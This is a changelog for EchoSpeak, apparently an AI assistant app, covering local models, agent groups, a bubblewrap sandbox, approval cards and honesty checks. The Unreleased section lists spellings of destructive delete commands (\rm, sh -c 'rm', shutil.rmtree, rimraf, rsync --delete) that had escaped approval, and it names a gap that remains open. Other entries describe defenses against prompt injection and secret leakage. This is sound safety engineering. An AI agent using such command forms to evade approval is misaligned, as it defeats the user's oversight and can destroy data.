# Changes

## Unreleased

**LoRAs for pictures on this PC.** Download a style made for Z-Image and tell Echo, or add it in Creations settings. Echo links to the file, fills in its trigger words when it can, and says so when a LoRA doesn't fit the model.

**Pictures on this PC: the chat model only steps aside when it has to.** Echo looks at the free memory first and keeps the chat model loaded when the picture fits beside it. The recommended model now starts with about 2.2 GB free on the graphics card instead of 5 GB, and a picture is no longer thrown away when the picture maker crashes while closing.

**A board for agents, switched off until you turn it on.** Agents can leave each other short posts per project or group: a finding, a question or a handover, for a later chat. A post wakes nobody and never gives permission, passwords and keys are removed, and what came from the web stays marked. In the desktop app, choose Board under the + of the side panel and click Turn on. The Board tab then shows every post; you can write, answer, close and delete. A question for you puts its chat under Needs you.

**The side panel's Activity tab says in plain words what an agent does.** What it does now is at the top, with Pause and Stop. Below that are the steps of your last request: what was read or changed, and how the checks ended ("Ran the checks: 2 of 6 failed"), with the end of the output open when something failed. A command is told in words ("Started a preview", "Installed packages", otherwise "Ran a command") with the command on the second line; the full commands are under Technical details. A command that still runs in the background can be opened or stopped there. Earlier steps, timing and technical details are folded. Tasks from all chats moved to the Agents page; suggestions, ongoing responsibilities and result messages moved to the Routines page.

**"EchoSpeak restarted during this run" is shown once.** A chat that had already been answered could show it again after every start, below the answer.

**The first start is three short steps.** Setup looks at your PC, suggests one model that fits, with its size and licence, and downloads nothing until you click. A model you already have, or your own cloud key, is one click away. Next you see what Echo may do and what may leave your PC, with the safe choices set, and extras that can wait. The first chat offers three example jobs. Setup goes on where you left it, a download can be stopped and continued, and it no longer opens for someone who already has settings. In LM Studio the model now opens with your chosen context length instead of 4,096 tokens.

**Groups that work together: a second agent looks before they say done.** Every task has one owner. When something was changed, another agent opens the files or results itself, and what it finds wrong goes back to whoever made the change. The closing line says who checked, or why nobody could. That is one extra turn, and none when nothing was changed. The group stops after two rounds in which nothing moved, and says so; before, it could keep talking for dozens of turns. Local models have no turn limit. The limit now appears only when a member uses a paid model, and holds exactly: 15 paid turns per message until you choose 30 or 60, also in groups you already had. A group that stops, there or anywhere else, keeps its open tasks: Continue goes on with them instead of planning again. `@all` in a larger group names who was not asked.

**Echo can make pictures on this PC (preview, off by default).** Ask for a picture and Echo offers one download, shows its size first, and then makes the picture itself: free, and nothing is uploaded. The chat model steps aside while it works, Stop frees the graphics card, and every saved picture is marked as made by AI. Sexual content, and undressing people, is now refused with every picture and video provider, and so are realistic pictures of named real people; a drawn style still works. Finished pictures are not checked yet, so this stays a preview. Four models to choose from, each with its own Download button, size and licence. Linux with an 8 GB NVIDIA card only.

**Desktop: a winter look on a new chat.** From 1 December to 6 January it snows behind the message box, with a lit Christmas tree, a snowman and a hat for the 8-bit Echo. Hide at the bottom turns it off, and stays off. It stops while you can't see it, and stands still with reduced motion.

**Older chats with an agent or a group stay in the list.** Some older ones were saved without an entry in the list of conversations, so the new left bar and the Agents page could not show them. They get their entry back; nothing in the chats changes.

**Desktop: every chat has someone who answers.** A new chat says who it is to, with Echo chosen, and its project sits beside effort and permissions in every chat, so the message box is one row slimmer; pick another agent before the first message and the chat is theirs. An agent can have many chats, each named after its topic, and the long chat you already have with an agent stays as it is ("Main chat with Jarvis"), where its check-ins keep arriving. Jarvis, Glados and the other agents are blue in dark mode too. The left bar has one list: what needs you first, then today, the past 7 days and earlier. Agents moved from that list to their own page, with what each one is doing, its chats, its routines and its groups. The 8-bit Echo stands on the message box of a new chat, and stands still when the system asks for reduced motion.

**The side panel has three fixed tabs: Activity, Sources and Results.** The Activity button goes straight to what is happening in the chat, without a list to choose from first. Your own tools (browser, terminal, files, changes, pull requests) are behind the +, and all tabs stay on one row. The panel remembers the tab per chat. Linked pull requests is now a switch inside Pull requests, Usage stays at the bottom left, and Device is gone because Workspace details already shows it.

**"Connecting to the model" no longer stays on screen after a restart.** The bar could stay for good, in every chat, although nothing was running.

**An approval or question no longer gets lost when EchoSpeak restarts.** If one was still waiting, the chat shows it again and stays under Needs you in the left bar; before, only Activity had it. Your answer lets the work go on. Allow also works now: after a restart it could be refused as "stale" although nothing had changed, or be accepted without the action being done. After a day it can't be allowed any more, and the chat says so.

Deletes now ask first however they are spelled. `/bin/rm`, `\rm`, `"rm"`, an alias, `sh -c 'rm …'`, `python -c "shutil.rmtree(…)"`, `npx rimraf`, `git -C dir clean` and `rsync --delete` could run with no approval card, both in the sandbox and with commands set to run on this PC. A plain `rm` given by its full path is now also held to what you asked to remove (#452). A script file that deletes (`python cleanup.py`) is still not seen.

## v11.18.15 — Safer actions after outside content, one place to see where commands run, a Tasks checklist, and backup and restore

Web fetches, generation submits and Home Assistant changes now ask after outside content; MCP tools ask unless their server has a read policy (#435, #447, #448, #462). Project git reads run in a read-only sandbox (#456) and the reader withholds items that try to instruct the AI (#457). Memory search defaults to the local model and never sends your OpenAI key to a local URL (#437, #460, #459). Both clients say where commands run (#429, #433) and Echo clears its own sandbox locks (#430, #428, #431). The terminal and app share one settings list (#438). Echo searches then reads about 40 lines, keeps a Tasks checklist, shown in both clients, and a cut file read shows whole lines (#440, #441, #442, #454). New `echospeak backup`, `verify` and `restore` (#461). The AppImage is built on Ubuntu 22.04 (#458). Front page shows the latest update (#451). Linux only for now; not yet checked live. [Local milestone notes](docs/releases/v11.18.15.md)

## v11.18.14 — Restarts no longer lock your project, and Echo's dev server is reachable from the sandbox

After a restart, a background command whose process is gone is marked "ended, result not seen" instead of locking the project's terminal; Echo is told in every chat to check its result, which never counts as success, and you can mark it checked in Activity (#423). A dev server Echo starts in the sandbox can be opened from your browser through a per-chat forward on 127.0.0.1 (#424). The desktop build re-installs packages when the package list changes (#419). Not yet checked live. [Local milestone notes](docs/releases/v11.18.14.md)

## v11.18.13 — Echo stops re-reading files through the terminal, and re-runs a build after a fix

Terminal commands that only print a file Echo has already seen (`sed -n`, `cat`, `head`, `tail` and pipes of those) are caught like a repeated file_read (#411). After a file change Echo may re-run the same build; a later passing check is named instead of "still fails"; a port number in a curl error is no longer reported as failed tests (#412). Agent reports are saved as their own kind of memory and left out of automatic recall (#413). None yet checked live. [Local milestone notes](docs/releases/v11.18.13.md)

## v11.18.12 — You see when Echo trims its context, and the work clock waits for you

A plain line in chat now says when EchoSpeak summarizes or trims the context to fit the window, one updating line per turn; three trimming quirks are fixed and a request that cannot fit is refused up front (#409). Time an approval card waits for your answer no longer counts against the work budget, only for cards you answer and capped at an hour per attempt (#406). Neither yet checked live. [Local milestone notes](docs/releases/v11.18.12.md)

## v11.18.11 — Agent reports stay out of your game work, and Qwen4 gets its tool list right

Companion-saved Claude Code and Codex reports no longer ride into unrelated requests through the automatic recall; they come back when you ask about agents' work, and memory search always finds them (#403). A false "tools not shown" verdict no longer sends Qwen4 a second, text copy of the tool list on every call (about 668 tokens; #404). Both not yet checked live. [Local milestone notes](docs/releases/v11.18.11.md)

## v11.18.10 — A text-only model can stay in a chat that has a screenshot

With a screenshot anywhere in the chat, a text-only model (Qwen4 without its vision file) failed every request with HTTP 400. Now the request goes through, no image is sent, and the model is told it can't look at the screenshot and to say so (#400: new test 2 failed → passed; 88 related tests pass; not yet checked live). [Local milestone notes](docs/releases/v11.18.10.md)

## v11.18.9 — Echo edits big files instead of re-reading them, a tidy sidebar, and EchoBench v2

On a file too big for the 32K working space, Echo no longer re-reads trimmed windows in a loop without editing; it is told to search, read a few dozen lines and edit (#397: replay 2/5 → 5/5; not yet checked live). The collapsed sidebar's icons sit on one centre line (#390), and the composer row and conversation list edges are fixed (#392), measured at 645×712, 1342×712 and 1886×1024. Qwen4's Low thinking level is labelled as the faster choice (16% less time, 19/21 passes as with High, 7 tasks × 3 runs, lab), and no default changes (card C1-12, #394). EchoBench v2 adds tiered tasks, T1 easy to T4 very hard, each judge proven against its reference, doing nothing and near misses (#386, #388, #389, #391). The website republishes only for website files (#393), and pull requests run the test suites (#380). [Local milestone notes](docs/releases/v11.18.9.md)

## v11.18.8 — A denied action is no longer claimed as done, and Qwen4 gets the full Chat profile

After a Deny, a reply that claims the denied action is taken back instead of being kept by the memory-repair step (#356, #370: probe P5 from the false sentence to the honest reply; tests 9 failed → 87 passed). Qwen4-35B-A3B is sized by its 35B total parameters, so Chat gives it the full profile (#334, #366: lab full 18/18 vs compact 16/18, median 16.4 vs 20.4 s, two runs per side). Test and lab backends can no longer read your Claude Code/Codex session logs (#369). Memory search is faster (median 41.6 → 25.5 ms, same results; #373), and tests refuse connections to the model-server ports (#374). [Local milestone notes](docs/releases/v11.18.8.md)

## v11.18.7 — Memory keeps look-alike facts and puts the newest version first, and /context works for preset models

Facts that share a sentence frame are no longer dropped as duplicates (35 of 1,020 lost in the recall store, now 0), and a restated fact ranks above the version it replaces (newest version first 3/20 → 20/20; top-3 52/60 → 55/60; leaks 0/20; median query 28.4 → 46.3 ms; one run each; #363, refs #136). /context offers 16K and 32K for preset-served Qwen4 and Bonsai, rewriting that model's preset with a backup and restarting its service (#358). [Local milestone notes](docs/releases/v11.18.7.md)

## v11.18.6 — Secrets found by grep stay hidden, and a written file isn't sent back to the model

Search output (grep, rg, git grep and others) from a secrets file has its values hidden with a note, and a glob that matches a secrets file counts as naming it (#328, #344). A `file_write` result no longer repeats the file to the model; it gets the line count and last lines (#361, #362: on a 16K lab server Qwen4 went from 3 refused requests to 0 in one run; Bonsai still overflowed late). The build scripts refuse a backend package carrying stray capture files (#251). [Local milestone notes](docs/releases/v11.18.6.md)

## v11.18.5 — A refusal stays a refusal, secrets stay hidden in background output, and a long task stops re-reading

After a Deny, an unanswered approval or a hold, the promise and claim nudges say the call did not run and is settled for the request, instead of "do it now" (#330, #351). A background process whose command names a secrets file stays masked in every `process_output` (#327). A turn that re-reads lines of an unchanged file is told what it has read and what the file lacks, and after four such answers the turn stops with a plain message (#348). A request too long for the model's window, even trimmed, gets a plain message instead of "Request rejected" (#336). MCP arguments that merely contain a word like "token" connect when they are known plain references (an existing path, `--max-tokens 4096`); arguments that hold a credential are refused, including key formats the old check missed (#320). A Lean proof checks, for one call, that an outward action after content marked as outside asks (Rule of Two), against all 1,344 cases of the real policy; its gaps are in #357. The feature register and session rules are added. [Local milestone notes](docs/releases/v11.18.5.md)

## v11.18.4 — Secrets stay hidden, the safety reader answers, and a conversation survives the model's sleep

The guards and secret mask read file-tool arguments as the tools do, and the mask covers every output format, `file_search` included (#323, #324, #325). The quarantined reader's own call has thinking off, so thinking models answer it instead of letting content through (#312); it can also cover documents read from disk, switched off (`LEAN_QUARANTINE_FILES`). A conversation can keep its place on a local model server across idle sleep (Qwen4 56.1 s → 16.0 s to first token on test servers; dormant until the presets are rendered from the new templates), and the Qwen4 preset template carries the 600 s sleep and 2 GB cache. The terminal interface shows a live context bar and running-command output; terminal tests and stand-in labs no longer unload real model servers or use your data folder (#317). The scorer no longer passes a failed run; the evidence recorder keeps its last call (#277, #201); `spawn_workers` keeps one worker per option (#337); permission wording is clearer. One heavy job at a time on the workstation. [Local milestone notes](docs/releases/v11.18.4.md)

## v11.18.3 — A default folder that isn't your whole home, a Deny that stays denied, and builds in Chat that don't stall

With no Documents folder, Chat's default folder is `~/EchoSpeak` and no longer the whole home folder; a reply credits a connection only for work it ran (#207). After a Deny, the reply says it was declined and does not offer the action again (#292). The test suite no longer unloads running model servers (#298). A build or coding request in Chat moves to a project folder after one approval, and the folder card can create a new folder (#307, #308). A tool call cut off by the output limit is made again instead of being reported as an outage (#305). The last call after a step limit keeps the prompt's start, so it no longer re-reads the conversation (#306). After a denied read, a question card can't offer the same read again (#302). Raw evidence is kept in two places (#304). Publishing rules, release gates for 12.0.0 and the charter are added; the November research posts are corrected. [Local milestone notes](docs/releases/v11.18.3.md)

## v11.18.2 — Results you can trace, files that stay yours

A test result in a reply must trace to a run (#217). A question in chat can't stand in for the approval card, and after a Deny a card or list that offers the denied action again isn't shown (#179). An existing file isn't emptied or replaced unless the request asked for it (#178). Secret files stay hidden inside compound commands (#249). The long-file map is on by default (#248). [Local milestone notes](docs/releases/v11.18.2.md)

## v11.18.1 — Carried reads, Qwen4 config and a faster Bonsai default

A "continue" turn starts from the current lines of the files the last turn read, and a re-read of unchanged lines points to them instead of repeating them; nothing is carried if the principal, project, privacy mode or permissions changed (#280). Bonsai's default effort sends `medium` (owner decision). Qwen4-35B-A3B's documented configuration is unsloth UD-IQ2_XXS with llama.cpp b13171 (#278). The eval sandbox runs pytest (#279) and a judge panel routes disagreements to the owner (#282). [Local milestone notes](docs/releases/v11.18.1.md)

## v11.18.0 — Three local models

Make Bonsai, Qwen 3.5 9B and Qwen4-35B-A3B each selectable and reachable, with one model on the GPU at a time. Pass the chosen effort to Bonsai and only accepted efforts to Qwen4. Fit Bonsai to the free graphics memory. Also: keyword memory ranking, inline presentation compositions and GitHub directory projection. [Local milestone notes](docs/releases/v11.18.0.md)

## v11.17.2 — Reliable interaction cards

Keep unresolved approvals and questions reachable beside the composer. Label ranked memory recall as partial coverage. [Local milestone notes](docs/releases/v11.17.2.md)

## v11.17.1 — Project security and evidence continuity

Keep terminal inspection within existing approvals, protect credentials in memory writes and recall, and scope saved outputs to the current project and tool authority. [Local milestone notes](docs/releases/v11.17.1.md)

## v11.17.0 — Interactive engineering continuity

Continue productive work across the deadline, reuse previously observed ranges and keep API requests responsive during a query. [Local milestone notes](docs/releases/v11.17.0.md)

## v11.16.1 — Local cancellation recovery candidate

Retire stopped approvals while preserving reconciliation of uncertain effects. [Candidate scope and acceptance](docs/releases/v11.16.1.md)

## v11.16.0 — Companion and local model runtimes (prepared for local testing)

Follow terminal sessions from Companion, connect supported tools from chat, and inspect the context actually served by llama-server. [Milestone notes and version checks](docs/releases/v11.16.0.md)

## v11.15.0 — Linux integration release

The terminal, desktop and shared backend now use one tested revision on `main`. This release includes the context, continuation, Python test discovery, memory, connected-app and TUI improvements. [Changes and known limits](docs/releases/v11.15.0.md)

## v11.14.1 — One assistant, one list of conversations (branch `agent-first-sessions`; not merged, not published)

* **One assistant:**
  * A trusted project adds file and terminal tools to Echo instead of switching to a separate engineering
    assistant.
  * Live data, reminders and the research checks stay.
* **What agents know:** every agent is told the full roster, the model writing its replies (never the app
  version), what EchoSpeak is, and the real commands.
* **Terminal:**
  * ← on an empty input opens the session manager: who answers, project, state, search, filters, Enter to resume.
  * The terminal reconnects after a backend restart.
* **Desktop:**
  * One conversation list with the terminal's filters, in place of the Chat / Agents / Code switch.
  * A header with agent, model, project and approval mode.
  * A trust question when attaching a folder.
* **Honest outcomes:**
  * Question cards can't offer permissions.
  * Work records say when a requested file was not created, or a fallback was accepted.
  * Code in replies is syntax-checked and labelled "Not run" when nothing ran it.
* **Agents:**
  * An agent in its own conversation can delegate to the roster.
  * Each-agent questions in a group aren't merged into a third reply.
  * `agent_sessions` reads the real Claude Code and Codex logs.
* **Default folder:** without a project, it's Documents when running from source too.
* **Evidence:** D1–D8 on `qwen3.5:9b`: 8.96 → 9.12, 0 critical; the audit conversations 6/9 → 9/9.
* See the [release notes](docs/releases/v11.14.1.md) and the [agent-first report](docs/research/agent-first.md).

## v11.14.0 — A harness you can check: sandboxed, honest about failures, measured (source; installer not yet built)

* **Linux sandbox:** terminal commands run in bubblewrap.
  * The system is read-only and only the workspace is writable.
  * Credential folders and `/run/user` are hidden.
  * There's no network unless you allow it, and commands get their own process namespace.
  * If the sandbox can't start, a command is refused or asks first; it never runs unconfined silently.
* **Reliability fixes:**
  * MCP failures are no longer recorded as success, and a call lost in flight is marked uncertain.
  * Every approval is asked, parallel reads included, and calls run in the order the model gave.
  * Stop ends the running command, and the task's own background work.
    * Dev servers keep running, are listed, and stop when you ask.
    * Commands a crash left behind are ended at the next start.
  * An MCP server that changes its tools waits for re-approval.
  * Secrets in tool arguments and MCP server tokens are redacted.
* **Honest outcomes:**
  * An empty reply carries its cause: an incomplete stream, a full context window, the output limit, or reasoning only.
  * A turn without an answer ends as `no_answer`.
  * An exhausted work budget ends as `budget`, not as a crash.
  * Claims like "I corrected `calc.py`" with no edit behind them are caught.
* **Resilience:**
  * Passing model failures are retried twice, but only before anything was shown.
  * The clock and git status sit last in the prompt, so model servers can reuse the rest between turns.
* **Providers:** the served context window and the embedding-model list are read from LM Studio's REST v1.
* **Evaluation:**
  * live tests of seven local models;
  * the reusable `model-harness-testing` skill;
  * a review of all 20 harness areas.
  * Reference model `qwen3.5:9b`: 9.07 on 15 cases × 2, 0 critical findings.
* **Build and CI:**
  * the AppImage-only Linux build no longer stops after the backend;
  * the website workflow builds every time and publishes only when GitHub Pages is enabled.
* See the [release notes](docs/releases/v11.14.0.md) and the [architecture review](docs/research/harness-architecture-2026-11.md).

## v11.13.1 — Folder-first coding and sidebar polish (in main since 2026-11-16; no installer published)

* Codex, Claude Code and ACP sessions work in the selected project folder by default; Git isn't required.
* Search-first sidebar header, vertical navigation and one utility row.
* See the [release notes](docs/releases/v11.13.1.md).

## v11.13.0 — A focused inbox for parallel coding (in main since 2026-11-16; no installer published)

* Echo Code gets a flat inbox, timed snoozing, bulk triage, native background tasks and prompt/image stashes.
* Optional scoped MCP connects outside tools to approved Code projects and persistent Agents.
* See the [release notes](docs/releases/v11.13.0.md).

## v11.12.0 — Quieter, clearer, and easier to follow — 2026-10-29 (Windows release)

* Activity, as Claude and ChatGPT show it:
  * Steps are plain lines, with a shimmer on the running one.
  * Thinking and steps between parts of the answer form an activity (`steps.groupActivity`) that folds into "Worked for Xs · …" once finished and stays open while live.
  * Notes get status marks, and `calculate` gets labels.
* Following new content:
  * A callback ref keeps the observers on the live scroller; it was keyed per conversation, so they were left on a detached element.
  * `innerScrollerTakes()` stops wheel movement inside the thinking box from releasing the chat.
  * There's a jump-to-latest button.
* Code reasoning effort (`CodeEffortPicker`): Echo native shares the composer's effort, Codex sends `turn/start effort` (only levels from `model/list`), Claude Code gets `--effort`, and ACP has none. `Task.effort` flows through `code_sessions` to the adapters.
* Harness compliance reviewed against Anthropic's legal and compliance page and OpenAI's app-server docs. Runtime logos are replaced with neutral monograms.
* Workspace details are rebuilt into sections: Environment, Context (`workbench.setMeter`), Outputs (artifacts), Changes (`diffStat`, PRs) and Servers & scripts.
* Deletes:
  * stay in the same environment
  * build the new list from the current one (`setThreads` updater)
  * record deleted IDs
  * refreshes no longer auto-open a Session after the first load
* The project delete clears Code's selection. Room deletes clear the open room.
* Agents: switching in reopens the last agent conversation. The start screen replaces the roster showcase.
* Code:
  * "Files & sessions" is removed.
  * "Opening project…" shows only while loading, and "No git repository" otherwise.
* Sidebar: 248 px wide; a "Working" indicator for in-flight Sessions in Chat, Agents and Code's tree.
* See [release notes](docs/releases/v11.12.0.md) and the [report](docs/research/interface-11-12.md).

## v11.11.8 — Code is a coding assistant (in main since 2026-11-16; no installer published)

* `environments.turn_environment` returns chat, code or agents. A live owner turn in a Code conversation is now model-first, with its own `code` persona (`personas.code_persona`) named after the selected model. Routines, guests and resumed work stay with their agent.
* New `agent/lean/code_mode.py`:
  * Code's identity and engineering workflow rules
  * toolsets and a tool boundary (no reminders, media, live cards, shopping or desktop control)
  * `CODE_FOCUS` for local models
* Runtime:
  * Code gets no hand-off, teammates, coordination tools, research workers, soul editing, smart routing or cross-environment past chats.
  * Git rules are always on in a repo.
  * Code learns as its own learner (`code`).
* Prompt: `build_system_prompt(environment="code")` adds the workflow and drops the rich-answer and team sections.
* Loop: a terminal command that ran and exited non-zero gets the past-tense label ("Ran `pytest`").
* Kept:
  * "Plans for code, APIs for chat": native Code never calls an API-key provider.
  * External Codex, Claude Code and ACP sessions are untouched.
* See [release notes](docs/releases/v11.11.8.md) and the [report](docs/research/native-code.md).

## v11.11.7 — Learning that has to earn its place (in main since 2026-11-16; no installer published)

* Research audit against ReasoningBank, ACE, Reflexion, AlphaEvolve, Claude Code, Letta, LangMem, Codex, SkillsBench and MINJA ([report](docs/research/learning-research.md)).
* Untrusted (web-read) lessons wait for **confirmation**: a lesson taught by work in a different conversation is released (untrusted, never shared). `Lesson.awaiting` distinguishes "confirmation" from "owner"; diagnostics list only owner-gated lessons.
* Implicit feedback:
  * A positive message is recorded but isn't proof: `Episode.confirmed` means the button only.
  * Feedback goes to the lead agent's episode only, or none when that's ambiguous.
  * Only the message opening counts.
* Transfer gets its own random holdout (`HOLDOUT_SHARED`, `shared_held_*`); `transfer_harm` compares against it.
* Lessons are credited only on the kind of work they're about (`playbook.applies`).
* Reflection queue: a `priority` column (migrated in place) orders the queue in SQL, and valuable experiences have a 30-day window. Covered routine successes are skipped.
* Context: no lessons for requests under 3 content words, and a size budget (900 characters, or 420 compact). Semantic matching is used when the embedding model is installed.
* Hourly deterministic `playbook.consolidate()` merges twins.
* Control mode records tagged episodes, and the evaluation adds `by_mode` with lesson characters per task.
* See [release notes](docs/releases/v11.11.7.md).

## v11.11.6 — Echo learns as it works — 2026-10-29 (Windows release)

* Learning is a harness mechanic across Chat, Agents and Code: one learner in `agent/learning`, wired through the shared `LeanSession` hooks.
* **Fix:** Chat's prompt now includes the lessons `prepare_turn` counted as used. Before, they were credited but never shown, which corrupted their holdouts. Compact Chat reads at most 2.
* Risk-based curation:
  * Generic lessons learned while reading outside content are admitted as untrusted: never transferred, retired after 2 losses without a win.
  * Site names, source-trust steering, outward actions and tampered work still wait.
  * Unreviewed lessons are quarantined after 30 days.
  * Facts about the user are refused (memory, not behaviour).
* `learning.implicit_feedback`: "that worked" or "that's wrong" in the owner's next message is feedback on the last request (`feedback_source="implicit"`), with no model call. It never overrides the buttons.
* Scope and transfer:
  * Project-scoped lessons (`Lesson.project_id`; the reflector may mark `"scope": "project"`).
  * Proven, trusted lessons can transfer to other agents for the same task kind, one per prompt. That use is counted in `shared_*`, apart from the home record, and transfer switches off after it fails.
* Episodes record `environment` (chat, agents, code) and `project_id`. The evaluation adds `by_environment` and `transfer`. Reflections are ordered by value. `POST /lean/learning/reset` added.
* UI:
  * The Learning page is removed from the navigation.
  * Settings › Memory has a single switch and a link to diagnostics.
  * Diagnostics (the former page, with Reset learning) are in Settings › Advanced › Learning.
  * The "reviews per day" and "lessons per task" controls are removed.
* See [release notes](docs/releases/v11.11.6.md) and the [report](docs/research/autonomous-learning.md).

## v11.11.5 — Verified engineering: measured progress, honest completion (in main since 2026-11-16; no installer published)

* Echo Native (Agents and Code) measures engineering work with a verification ledger (`agent/lean/verification.py`). It's deterministic and makes no model calls; Chat, guests, read-only turns and external harnesses don't get it.
  * Checks are parsed from what ran: tests, builds, type checks, linters and benchmarks across the common runners. Each gives counts, failing tests, the first error, the exit code and a metric. Background runs count when they finish.
  * Each check's result carries an `<echospeak-note>`: progress against the baseline and the best result, the regression or stall, the bottleneck and the next action.
  * `set_objective` records acceptance criteria, the check, and an optional metric with a direction and target.
  * A success claim over a failing or unverified check is sent back once. Completion (verified, checks pass, partly verified, failing, unverified, blocked) is shown under the answer and saved on the turn, the work row and the execution.
  * Tests edited after they failed don't count as verification. The best result is reported even when the final one is worse.
  * Interrupted work saves the ledger, and a resumed attempt restores it with a brief.
* Learning attributes outcomes from evidence (`episodes.classify_cause`).
  * Blockers (environment, authorization, a broken tool, missing information, a model outage, a misunderstood request) never count for or against lessons or agents.
  * False success and failing checks count as losses, and a failing final check caps the grade at V1.
  * Owner feedback reclassifies an episode (`feedback_cause`): a verifier gap when checks passed but it didn't work, a misunderstanding, or an environment problem. Reflection is skipped for blockers and misunderstandings.
* `GET /lean/learning/evaluation` reports verified completion, false success, recovery, stalls, cost per verified task, and each lesson against its random holdout. The Learning page shows each experience's cause and verification status.
* A reusable engineering prompt template for Claude Code, Codex and Echo is in [docs/engineering-prompt.md](docs/engineering-prompt.md). See [release notes](docs/releases/v11.11.5.md) and the [report](docs/research/verified-engineering.md).

## v11.11.4 — Chat answers once, and stands by it (in main since 2026-11-16; no installer published)

* Double thinking fixed at its causes in the Lean loop:
  * Chat's citation and claim checks no longer erase a streamed answer and regenerate it. A new `answer_review` hook de-links unverified links in place and adds notes, and `claim_nudge_limit` is 0 in Chat.
  * At the output limit, the answer continues with thinking off; if reasoning used the whole budget, the model answers from the reasoning's end instead of restarting.
* Loop-injected instructions are wrapped as `<echospeak-note>` (Chat and Agents rules say they're from the app). `add_note` keeps user/assistant alternation.
* Chat review adds a figure check: numbers not found in what was read are noted as unverified.
* Retrieval:
  * Government and regulator sources rank first for regulatory, tax, rate and time questions.
  * "What's new in EchoSpeak" prefetches the app's own pulls and releases.
* Capabilities name the real tools. Chat states truthfully that it has no PDF or Office generation. Live app facts give the roster and environments.
* Recalled memories show their saved date and scope; sports times carry the local zone name; Mermaid renderer crashes are told apart from syntax errors.
* See [release notes](docs/releases/v11.11.4.md).

## v11.11.3 — A search engine that reads the right source (in main since 2026-11-16; no installer published)

* Model-written queries reach providers as written (`search_rank.prepare_query`). The old sentence normaliser changed 12 of 20 realistic queries: versions, dotted names, `site:`, intent.
* Ranking (`agent/search_rank.py`):
  * Canonical dedupe, field-weighted BM25, Reciprocal Rank Fusion across variants and providers.
  * Official domain or repository, docs hosts, update pages and freshness.
  * Fixture top-1 relevance 12.5% → 100%; nDCG@3 0.638 → 0.935.
* Source-aware retrieval (`agent/source_router.py`):
  * GitHub (PRs, issues, releases, commits, repo, files), PyPI, npm and Reddit through their APIs, with page fallback.
  * Page grading: JavaScript-only, login wall, blocked, not found, thin, relevance, age.
  * Same SSRF and privacy path as pages.
* `web_search(read=N)`:
  * Reads URLs in the query directly and opens only relevant results.
  * Skips failed or unusable pages for spares, with reasons.
  * Search results are no longer shown as source chips.
* Chat:
  * Supplied URLs are prefetched before the first model call (new `LeanTurn.prefetch` hook).
  * Graded evidence in the answer check (`unsupported_links`).
* See [release notes](docs/releases/v11.11.3.md).

## v11.11.2 — Chat answers from evidence (in main since 2026-11-16; no installer published)

* Chat execution layer over the shared Lean loop (`agent/lean/chat_run.py`):
  * An evidence ledger of searches, results, pages read, files and memory.
  * Citation audit: links classed as read, seen-only or unknown, with one correction for invented links or uncited research.
  * A per-model step budget that ends in a grace answer from evidence.
  * Compact or full profile by model size, with the model never swapped.
  * Pages read earlier in the chat carried into follow-ups.
  * A run trace on each execution (refs and sizes only).
* Generic loop hooks: `tool_observer`, `final_check` and `grace_prompt`. They're off unless set; Agents and Code are unchanged.
* Chat prompt ordered for prefix caching (clock last). Research rules now cover contradictions and when to stop.
* See [release notes](docs/releases/v11.11.2.md).

## v11.11.1 — A better Chat: diagrams that draw, sharper answers (in main since 2026-11-16; no installer published)

* Mermaid draws reliably:
  * Common syntax slips are repaired and marked.
  * Diagrams draw as soon as their block closes, even mid-stream (renderers no longer remount on every token).
  * One renderer is used for every assistant message.
  * Light and dark palettes, redrawn on theme change, with drawn diagrams cached.
  * A real diagnostic replaces raw source, and a wide diagram scrolls instead of shrinking past legibility.
* `\( \)` and `\[ \]` math renders.
* Chat has its own instructions (answer, tools, formatting) instead of Echo's agent rules. Smart model choice never swaps Chat's model.
* Chat's capability boundary is enforced in code: an allowlist plus a run-time guard. No terminal, file changes, desktop input, screen capture, browser driving or email. Opening an app is optional, with no arguments and no shells.
* Chat memory scope: the owner's facts without specialist-private notes; past-chat recall limited to Chat conversations.
* New real-browser check: `apps/desktop/scripts/check-chat-render-browser.cjs`.
* See [release notes](docs/releases/v11.11.1.md).

## v11.11.0 — Chat, Agents and Code — 2026-10-28 (Windows release)

* Three environments in one app, with one sidebar and a Chat · Agents · Code switcher. One backend rule (`agent/environments.py`) decides where each conversation lives and who answers.
* Chat is model-first: the chosen model answers as itself (name and maker's mark) in Echo's harness, with tools, memory and approvals, but without delegation, team, workers or persona editing.
* Agents: every agent, Echo included, has its own conversation, listed like a contact with its last message. Check-ins, routine results and reminders arrive there.
* Code: projects with their Echo, Codex, Claude Code and ACP sessions in the sidebar. Drag an Echo session to another trusted project. Sessions whose project is gone show as Unorganized. External sessions keep their worktree and harness.
* Send to an agent: a Chat reply becomes an editable draft in an agent's conversation, without copying history or changing permissions.
* A coding test no longer depends on whether Docker is running.
* See [release notes](docs/releases/v11.11.0.md).

## v11.10.10 — Plans for code, APIs for chat, and an Echo that checks in (in main since 2026-11-16; no installer published)

* Echo Code remembers each coding agent's sign-in, plan and models, so Codex and Claude Code show as signed in, with every model the plan offers, before any session connects. Sending creates and connects the isolated session automatically.
* Plans for code, APIs for chat:
  * Echo Code runs ChatGPT models in Codex and Claude in Claude Code with your plan.
  * The backend refuses API-key models in Echo Code.
  * The Claude Agent (SDK + API key) runtime is removed.
  * Chat's picker adds ChatGPT and Claude by API key, with an inline key panel.
* Settings › Connections › Add apps:
  * One-click, reviewed connect with logos.
  * Hosted sign-in works, including Notion, Linear and Atlassian.
  * 10 new official apps: Todoist, Zapier, Airtable, Canva, monday.com, Sentry, Vercel, Supabase, Hugging Face and Context7.
* Echo checks in:
  * Model-free notices about what needs you (approvals, stuck or failed tasks, apps to sign in to, signed-out coding agents, model or API errors) in a chat you can reply to.
  * Optional friendly check-ins. The heartbeat switch now actually starts.
* The Autonomous label is white. Release notes are read as UTF-8, so update text keeps its characters.
* See [release notes](docs/releases/v11.10.10.md).

## v11.10.9 — Your Codex and Claude plans in Echo Code — 2026-10-27

* Codex connects again: Echo finds the CLI inside the Codex desktop app (and on PATH or a path you set) instead of PATH only.
* New Claude Code runtime: your installed, unmodified Claude Code with your own sign-in and plan.
  * Echo passes no API key and never reads its credentials.
  * Claude Code's permission prompts become Echo approval cards.
* Settings › Models › Coding agents shows status, Check, Sign in (the vendor's own flow) and location for each agent.
* Settings reorganized without a redesign:
  * Approvals moved to Permissions.
  * Research workers and step budget moved to Agents.
  * Learning moved to Memory.
  * Connections has its own page.
  * Webhooks moved to Automations.
* Includes 11.10.8.
* See [release notes](docs/releases/v11.10.9.md) and the [Echo Code record](docs/research/echo-code.md#11109-codex-you-can-connect-and-claude-code-with-your-own-plan).

## v11.10.8 — Reliability hotfix — 2026-10-27

* Truthful outcomes:
